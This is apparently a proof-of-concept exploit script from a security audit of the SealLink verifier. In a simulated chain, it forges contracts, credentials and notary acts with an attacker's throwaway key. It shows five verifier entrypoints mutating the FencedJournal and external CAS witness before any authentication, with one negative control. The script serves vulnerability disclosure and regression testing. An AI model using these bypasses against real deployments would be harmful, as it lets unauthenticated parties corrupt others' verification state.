#!/usr/bin/env python3
"""PoC H-01 [HIGH]: Bypass & Incomplete Closure of D22-FIX-05 (R21-3 H-01) — Unauthenticated
Pre-Auth FencedJournal & External CAS Witness Mutation Across 5 Public Verifier Entrypoints.

Target: SealLink v1.0.0-draft.22 @ commit 20750efe02d677e7ec7922bb781577bebe9f4c81
Root Cause:
  1. tools/seallink_verifier.py:8758-8796 (`verify_assent` / `verify_contract_assents` — DIRECT BYPASS of D22-FIX-05!):
     D22-FIX-05 passed `journal if ok_s else None` to `_verify_rebound_pin`, where `ok_s` checks the
     signature against the CALLER-SUPPLIED `contract.parties[].signing_policy` BEFORE calling
     `resolve_role_policy(pnrec, "grant", party["signing_policy"])` at line 8794!
     An unauthenticated attacker with ZERO victim keys and ZERO on-chain txs builds a synthetic
     `contract_obj` pairing victim's `name_pin` (`id/dead-org`) with attacker's own random `signing_policy`,
     signs `assent_env` with `k_atk` (`ok_s == True`), and forces a durable closure write + external CAS
     witness advance (`ew["pos"] += 1`) before `resolve_role_policy` ever runs!
  2. tools/seallink_verifier.py:13897-13928 (`verify_termination` autonomous branch — DIRECT BYPASS of D22-FIX-05!):
     Exact same bypass: caller-supplied `contract_obj` pairs victim's `name_pin` with attacker's own
     `signing_policy`, signs `term_env` with `k_atk`, and invokes `_verify_rebound_pin(..., journal=journal)`
     with ZERO victim keys and ZERO on-chain txs!
  3. tools/seallink_verifier.py:4803-4837 (`verify_auth_upgrade` — MISSED by D22-FIX-05!):
     Calls `_verify_rebound_pin(..., journal=journal)` at line 4803 BEFORE authenticating `auth_proof`
     at line 4819! Any provisional user (zero Namecoin registration, zero on-chain txs) naming ANY
     victim's ended origin with `auth_proof=None` mutates `FencedJournal` + external CAS witness!
  4. tools/seallink_verifier.py:3899-3963 (`verify_issuer_role_at_height` — MISSED by D22-FIX-05!):
     Calls `_verify_rebound_pin(..., journal=journal)` (`:3899`) and `_record_closure_checked(..., "CRED_ISSUER_CLOSED")`
     (`:3946`) BEFORE `sl.verify_signature_set(..., expected_policy=rpol)` (`:3956`)!
     Plus `verify_credential` (`:8997, :9012`) calls `_verify_rebound_pin` / `verify_origin_and_status` on
     `subject` with `journal=journal` BEFORE verifying the issuer signature (`:9027`).
     An unauthenticated attacker with ZERO victim keys anchoring a 1-sat permissionless OP_RETURN (`0x09`/`0x04`)
     for a FORGED revocable credential or notary act mutates `FencedJournal` + external CAS witness before
     signature verification rejects the envelope!

Runs with strict Draft 2020-12 JSON Schema validation (`enforce_schemas=True, require_jsonschema=True`).
Includes explicit POSITIVE EXPLOIT ASSERTIONS across all 5 vectors and NEGATIVE CONTROL on `verify_auth_challenge`
(where D22-FIX-05 properly leaves `j.pos == 0`, `ew["pos"] == 0`, `closures == 0`).
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import ChainView, FencedJournal, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
CHAIN_SCOPE = ("main", GENESIS)
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def fresh_journal(label: str) -> tuple[FencedJournal, dict[str, Any]]:
    jid = h32(label)
    j = FencedJournal(jid, write_token=1, chain_scope=CHAIN_SCOPE)
    ew = {
        "journal_id": jid,
        "pos": j.pos,
        "commitment": j.commitment,
        "active_write_token": 1,
        "network": "main",
        "genesis": GENESIS,
    }
    j.external_witness = ew
    return j, ew


def build_world() -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    blocks = {bh(h): h for h in range(748000, tip_h + 1)}
    block_times = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}

    k_fund = kp("fund")
    fund_txid = h32("fund")
    w_in = {"prev_txid": fund_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_fund["cpk"]]}

    def mk_tx(txid: str, h: int, outs: list[dict[str, Any]], inputs: list[dict[str, Any]] | None = None, version: int = 2) -> dict[str, Any]:
        out_map = {}
        for o in outs:
            v_idx = o["vout"]
            out_map[str(v_idx)] = {k: v for k, v in o.items() if k != "vout"}
        return {
            "version": version,
            "confirmed_height": h,
            "block_hash": bh(h),
            "block_time": block_times[str(h)],
            "inputs": inputs if inputs is not None else [w_in],
            "outputs": out_map,
        }

    txs: dict[str, Any] = {
        fund_txid: mk_tx(fund_txid, 748000, [{"vout": 0, "value_sat": 1_000_000, "script_pubkey_hex": k_fund["spk"]}], inputs=[]),
    }
    names: dict[str, Any] = {}

    def add_name(name: str, reg_txid: str, owner_k: dict[str, Any], val: dict[str, Any], h_reg: int) -> dict[str, Any]:
        vb = json.dumps(val, separators=(",", ":"), sort_keys=True).encode()
        out_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(owner_k["spk"]), name=name.encode(), rand=h32(name).encode()[:20], value=vb).hex()
        txs[reg_txid] = mk_tx(reg_txid, h_reg, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_spk}], version=0x7100)
        reg_op = {"txid": reg_txid, "vout": 0}
        names[name] = {
            "registration": reg_op,
            "expired": False,
            "expires_at_height": tip_h + 35000,
            "history_truncated": False,
            "updates": [
                {
                    "op": "NAME_FIRSTUPDATE",
                    "txid": reg_txid,
                    "vout": 0,
                    "confirmed_height": h_reg,
                    "block_hash": bh(h_reg),
                    "output_script_hex": out_spk,
                    "owner_policy": owner_k["owner_pol"],
                    "firstupdate_self_funded": True,
                }
            ],
        }
        return reg_op

    # 1. Trusted origin certifier id/gov
    k_gov_o, k_gov_c = kp("gov-o"), kp("gov-c")
    gov_reg = add_name("id/gov", h32("gov-reg"), k_gov_o, {"link": {"cred": k_gov_c["xonly"]}}, 748100)

    # 2. Public ended autonomous origin id/dead-org (attacker has ZERO keys!)
    k_dead_o, k_dead_g, k_dead_c, k_dead_n, k_dead_init = (
        kp("dead-o"), kp("dead-g"), kp("dead-c"), kp("dead-n"), kp("dead-init")
    )
    k_dead_bind, k_dead_stat = kp("dead-bind"), kp("dead-stat")
    seals_tx = h32("dead-seals")
    txs[seals_tx] = mk_tx(
        seals_tx,
        748120,
        [
            {"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_dead_bind["spk"]},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_dead_stat["spk"]},
        ],
    )
    dead_orig_p = {
        "type": "seallink-origin/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_class": "organization",
        "issuer": {"name": "id/gov", "registration": gov_reg, "owner_policy": k_gov_o["owner_pol"], "role_policy": k_gov_c["role_pol"]},
        "request_sha256": h32("dead-req"),
        "subject_initial_key": k_dead_init["xonly"],
        "binding_seal": {"txid": seals_tx, "vout": 0, "script_policy": k_dead_bind["owner_pol"]},
        "status_seal": {"txid": seals_tx, "vout": 1, "script_policy": k_dead_stat["owner_pol"]},
        "claims": {"intended_name": "id/dead-org", "intended_owner_policy": k_dead_o["owner_pol"]},
        "name_recovery": {"mode": "none"},
    }
    dead_orig_env = sign_env(dead_orig_p, k_gov_c)
    dead_oid = sl.object_id(dead_orig_p)
    orig_anc_tx = h32("dead-orig-0x09")
    txs[orig_anc_tx] = mk_tx(orig_anc_tx, 748130, [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(dead_orig_env)).hex()}])

    dead_reg = add_name(
        "id/dead-org",
        h32("dead-reg"),
        k_dead_o,
        {"link": {"origin": dead_oid, "grant": k_dead_g["xonly"], "cred": k_dead_c["xonly"], "notary": k_dead_n["xonly"]}},
        748150,
    )
    dead_pin = {"name": "id/dead-org", "registration": dead_reg, "owner_policy": k_dead_o["owner_pol"]}
    dead_nb = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": dead_oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/dead-org",
        "registration": dead_reg,
        "owner_policy": k_dead_o["owner_pol"],
    }
    bind_tx = h32("dead-bind-0x0c")
    txs[seals_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    txs[bind_tx] = mk_tx(
        bind_tx,
        748155,
        [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x0C, sl.object_id(dead_nb), reg_txid_hex=dead_reg["txid"], reg_vout=0).hex()}],
        inputs=[{"prev_txid": seals_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_dead_bind["cpk"]]}],
    )

    # 0x0d end frame spending status_seal -> SUBJECT_ENDED
    end_p = {
        "type": "seallink-end/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": dead_oid,
        "issuer": {"name": "id/gov", "registration": gov_reg, "owner_policy": k_gov_o["owner_pol"], "role_policy": k_gov_c["role_pol"]},
        "status_prev_outpoint": {"txid": seals_tx, "vout": 1},
        "reason": "dissolution",
        "basis_sha256": h32("dissolution-basis"),
        "issued_at": now - 5000,
    }
    end_env = sign_env(end_p, k_gov_c)
    end_tx = h32("dead-end-0x0d")
    txs[seals_tx]["outputs"]["1"]["spent_by_txid"] = end_tx
    txs[end_tx] = mk_tx(
        end_tx,
        748200,
        [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex()}],
        inputs=[{"prev_txid": seals_tx, "prev_vout": 1, "witness": [DUMMY_DER, k_dead_stat["cpk"]]}],
    )
    dead_ob = {
        "origin": dead_orig_env,
        "origin_anchor_txid": orig_anc_tx,
        "name_binding": dead_nb,
        "name_binding_txid": bind_tx,
        "end_record": end_env,
    }

    # 3. Attacker's throwaway keypair (ZERO victim/gov keys!)
    k_atk = kp("unauth-attacker")
    att_seal_tx = h32("att-seal")
    txs[att_seal_tx] = mk_tx(att_seal_tx, 748900, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_atk["spk"]}])
    att_seal = {"txid": att_seal_tx, "vout": 0, "script_policy": k_atk["owner_pol"]}

    # Forged revocable credential + 1-sat permissionless 0x09 anchor (signed by k_atk, NOT id/dead-org!)
    forged_cred_p = {
        "type": "seallink-credential/1",
        "network": "main",
        "genesis": GENESIS,
        "credential_kind": "test-claim",
        "issuer": {**dead_pin, "role_policy": k_dead_c["role_pol"]},
        "subject": {"mode": "name", "name_pin": dead_pin},
        "claims": {"ok": "yes"},
        "lifecycle": "revocable",
        "revocation_seal": att_seal,
        "not_before_height": 749000,
        "issued_at": now - 1000,
    }
    forged_cred = sign_env(forged_cred_p, k_atk)
    cred_txid = h32("forged-cred-0x09")
    txs[cred_txid] = mk_tx(cred_txid, 749000, [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(forged_cred)).hex()}])

    # Forged revocable notary act + 1-sat permissionless 0x04 anchor (signed by k_atk, NOT id/dead-org!)
    forged_notary_p = {
        "type": "seallink-notary/1",
        "network": "main",
        "genesis": GENESIS,
        "act_kind": "fact-attestation",
        "notary": {**dead_pin, "role_policy": k_dead_n["role_pol"]},
        "lifecycle": "revocable",
        "notary_seal": att_seal,
        "target_sha256": h32("fact"),
        "details": {"kind": "fact-attestation", "fact_schema": "test/v1", "fact_sha256": h32("fact")},
        "tip_height": 749000,
        "tip_hash": bh(749000),
        "attested_at": now - 1000,
    }
    forged_notary = sign_env(forged_notary_p, k_atk)
    notary_txid = h32("forged-notary-0x04")
    txs[notary_txid] = mk_tx(notary_txid, 749000, [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x04, sl.content_addr(forged_notary)).hex()}])

    cv = ChainView(
        {
            "network": "main",
            "genesis": GENESIS,
            "tip_height": tip_h,
            "tip_hash": bh(tip_h),
            "tip_header_time": now,
            "tip_first_sight": now,
            "tip_median_time_past": now - 300,
            "now": now,
            "clock_watermark": now,
            "clock_source": "operational_utc",
            "credible_utc_interval": [now - 5, now + 5],
            "best_header_height": tip_h,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "observation_bracket": {
                "consistent": True,
                "start": {"hash": bh(tip_h), "height": tip_h},
                "end": {"hash": bh(tip_h), "height": tip_h},
            },
            "comparison_peers": [{"id": "p1", "healthy": True, "height": tip_h, "hash_at_tip": bh(tip_h)}],
            "blocks": blocks,
            "block_times": block_times,
            "txs": txs,
            "names": names,
        }
    )

    return {
        "v": Tier1Verifier("main", GENESIS, trusted_origin_issuer_pins=[{"name": "id/gov", "registration": gov_reg}], enforce_schemas=True, require_jsonschema=True),
        "cv": cv,
        "now": now,
        "k_atk": k_atk,
        "k_dead_g": k_dead_g,
        "k_gov_o": k_gov_o,
        "dead_pin": dead_pin,
        "dead_reg": dead_reg,
        "dead_ob": dead_ob,
        "forged_cred": forged_cred,
        "cred_txid": cred_txid,
        "forged_notary": forged_notary,
        "notary_txid": notary_txid,
    }


def main() -> None:
    print("=== PoC H-01 [HIGH]: D22-FIX-05 Bypass & Residual Pre-Auth Journal/CAS Mutation (5 Entrypoints) ===")
    w = build_world()
    v, cv, now, k_atk, dead_pin, dead_ob = w["v"], w["cv"], w["now"], w["k_atk"], w["dead_pin"], w["dead_ob"]

    # NEGATIVE CONTROL (exact A/B control against Exploit 1):
    # When contract.parties[0].signing_policy is victim's real link.grant key, D22-FIX-05 sets ok_s=False and
    # passes journal=None into _verify_rebound_pin -> REFUSE SUBJECT_ENDED with 0 journal/CAS mutations!
    j_neg, ew_neg = fresh_journal("neg-assent-real-pol")
    real_pol_contract = {
        "type": "seallink-contract/1",
        "network": "main",
        "genesis": GENESIS,
        "profile": "seallink-profile-mail/1",
        "contract_salt": h32("salt-h01-neg"),
        "window": {"not_before_height": 748000, "not_after_height": 760000},
        "clause_commitments": [h32("cl0")],
        "parties": [
            {"party_id": "p1", "role": "client", "name_pin": dead_pin, "signing_policy": w["k_dead_g"]["role_pol"]},
            {"party_id": "p2", "role": "provider", "signing_policy": w["k_gov_o"]["role_pol"]},
        ],
    }
    neg_assent = sign_env(
        {
            "type": "seallink-assent/1",
            "network": "main",
            "genesis": GENESIS,
            "target_type": "seallink-contract/1",
            "target_id": sl.object_id(real_pol_contract),
            "party_id": "p1",
            "party_role": "client",
            "party_name": "id/dead-org",
            "issued_at": now - 10,
            "expires_at": now + 3600,
            "nonce": h32("assent-neg"),
        },
        k_atk,
    )
    r_neg = v.verify_assent(neg_assent, real_pol_contract, dead_ob, cv, journal=j_neg)
    print(f"[NEGATIVE CONTROL] verify_assent (victim key, D22-FIX-05): {r_neg.verdict} {r_neg.refusal_code:20s} | j.pos={j_neg.pos} ew.pos={ew_neg['pos']} closures={len(j_neg.closures)}")
    assert r_neg.verdict == "REFUSE" and r_neg.refusal_code == "SUBJECT_ENDED" and j_neg.pos == 0 and ew_neg["pos"] == 0 and len(j_neg.closures) == 0

    # Synthetic contract pairing victim's NamePin with attacker's own signing_policy (ZERO victim keys, ZERO on-chain txs!)
    fake_contract = {
        "type": "seallink-contract/1",
        "network": "main",
        "genesis": GENESIS,
        "profile": "seallink-profile-mail/1",
        "contract_salt": h32("salt-h01"),
        "window": {"not_before_height": 748000, "not_after_height": 760000},
        "clause_commitments": [h32("cl0")],
        "parties": [
            {"party_id": "p1", "role": "client", "name_pin": dead_pin, "signing_policy": k_atk["role_pol"]},
            {"party_id": "p2", "role": "provider", "signing_policy": w["k_gov_o"]["role_pol"]},
        ],
    }

    # EXPLOIT 1: verify_assent / verify_contract_assents (DIRECT ZERO-KEY, ZERO-TX BYPASS OF D22-FIX-05!)
    j1, ew1 = fresh_journal("exp1-assent")
    assent_env = sign_env(
        {
            "type": "seallink-assent/1",
            "network": "main",
            "genesis": GENESIS,
            "target_type": "seallink-contract/1",
            "target_id": sl.object_id(fake_contract),
            "party_id": "p1",
            "party_role": "client",
            "party_name": "id/dead-org",
            "issued_at": now - 10,
            "expires_at": now + 3600,
            "nonce": h32("assent-n1"),
        },
        k_atk,
    )
    r1 = v.verify_assent(assent_env, fake_contract, dead_ob, cv, journal=j1)
    print(f"[EXPLOIT 1] verify_assent (attacker-key contract):     {r1.verdict} {r1.refusal_code:20s} | j.pos={j1.pos} ew.pos={ew1['pos']} closures={len(j1.closures)}")
    assert r1.verdict == "REFUSE" and r1.refusal_code == "SUBJECT_ENDED" and j1.pos == 1 and ew1["pos"] == 1 and len(j1.closures) == 1

    # EXPLOIT 2: verify_termination autonomous branch (DIRECT ZERO-KEY, ZERO-TX BYPASS OF D22-FIX-05!)
    j2, ew2 = fresh_journal("exp2-termination")
    term_env = sign_env(
        {
            "type": "seallink-termination/1",
            "network": "main",
            "genesis": GENESIS,
            "contract_id": sl.object_id(fake_contract),
            "termination_branch": "either_party",
            "reason": "unauth-cas-bump",
            "issued_at": now - 10,
        },
        k_atk,
    )
    r2 = v.verify_termination(term_env, fake_contract, cv, origin_bundle=dead_ob, journal=j2)
    print(f"[EXPLOIT 2] verify_termination (attacker-key contract):{r2.verdict} {r2.refusal_code:20s} | j.pos={j2.pos} ew.pos={ew2['pos']} closures={len(j2.closures)}")
    assert r2.verdict == "REFUSE" and r2.refusal_code == "SUBJECT_ENDED" and j2.pos == 1 and ew2["pos"] == 1 and len(j2.closures) == 1

    # EXPLOIT 3: verify_auth_upgrade (auth_proof=None — ZERO victim keys, ZERO on-chain txs!)
    j3, ew3 = fresh_journal("exp3-auth-upgrade")
    up_nonce = h32("up-nonce")
    j3.auth_nonces[up_nonce] = {
        "purpose": "auth-upgrade",
        "service_id": "https://svc.example",
        "account_id": "acct-1",
        "issued_at": now - 10,
        "expires_at": now + 60,
        "used": False,
    }
    up_env = sign_env(
        {
            "type": "seallink-auth-upgrade/1",
            "network": "main",
            "genesis": GENESIS,
            "service_id": "https://svc.example",
            "account_id": "acct-1",
            "name": "id/dead-org",
            "firstupdate_txid": w["dead_reg"]["txid"],
            "auth_alg": "bip340",
            "auth_pubkey": k_atk["xonly"],
            "nonce": up_nonce,
            "issued_at": now - 10,
            "expires_at": now + 60,
        },
        k_atk,
    )
    r3 = v.verify_auth_upgrade(up_env, "https://svc.example", k_atk["xonly"], cv, j3, expected_account_id="acct-1", auth_proof=None, origin_bundle=dead_ob)
    print(f"[EXPLOIT 3] verify_auth_upgrade (auth_proof=None):     {r3.verdict} {r3.refusal_code:20s} | j.pos={j3.pos} ew.pos={ew3['pos']} closures={len(j3.closures)}")
    assert r3.verdict == "REFUSE" and r3.refusal_code == "SUBJECT_ENDED" and j3.pos == 1 and ew3["pos"] == 1 and len(j3.closures) == 1

    # EXPLOIT 4: verify_credential (revocable, FORGED signature!)
    j4, ew4 = fresh_journal("exp4-credential")
    r4 = v.verify_credential(w["forged_cred"], w["cred_txid"], cv, journal=j4, origin_bundle=dead_ob, issuer_origin_bundle=dead_ob)
    print(f"[EXPLOIT 4] verify_credential (forged sig):            {r4.verdict} {r4.refusal_code:20s} | j.pos={j4.pos} ew.pos={ew4['pos']} closures={len(j4.closures)}")
    assert r4.verdict == "REFUSE" and r4.refusal_code == "SUBJECT_ENDED" and j4.pos == 1 and ew4["pos"] == 1 and len(j4.closures) == 1

    # EXPLOIT 5: verify_notary_act (revocable, FORGED signature!)
    j5, ew5 = fresh_journal("exp5-notary")
    r5 = v.verify_notary_act(w["forged_notary"], w["notary_txid"], cv, journal=j5, origin_bundle=dead_ob)
    print(f"[EXPLOIT 5] verify_notary_act (forged sig):            {r5.verdict} {r5.refusal_code:20s} | j.pos={j5.pos} ew.pos={ew5['pos']} closures={len(j5.closures)}")
    assert r5.verdict == "REFUSE" and r5.refusal_code == "SUBJECT_ENDED" and j5.pos == 1 and ew5["pos"] == 1 and len(j5.closures) == 1

    print("H-01 REPRODUCED SUCCESSFULLY (5/5 unauthenticated pre-auth journal & external CAS witness mutations confirmed).")


if __name__ == "__main__":
    main()
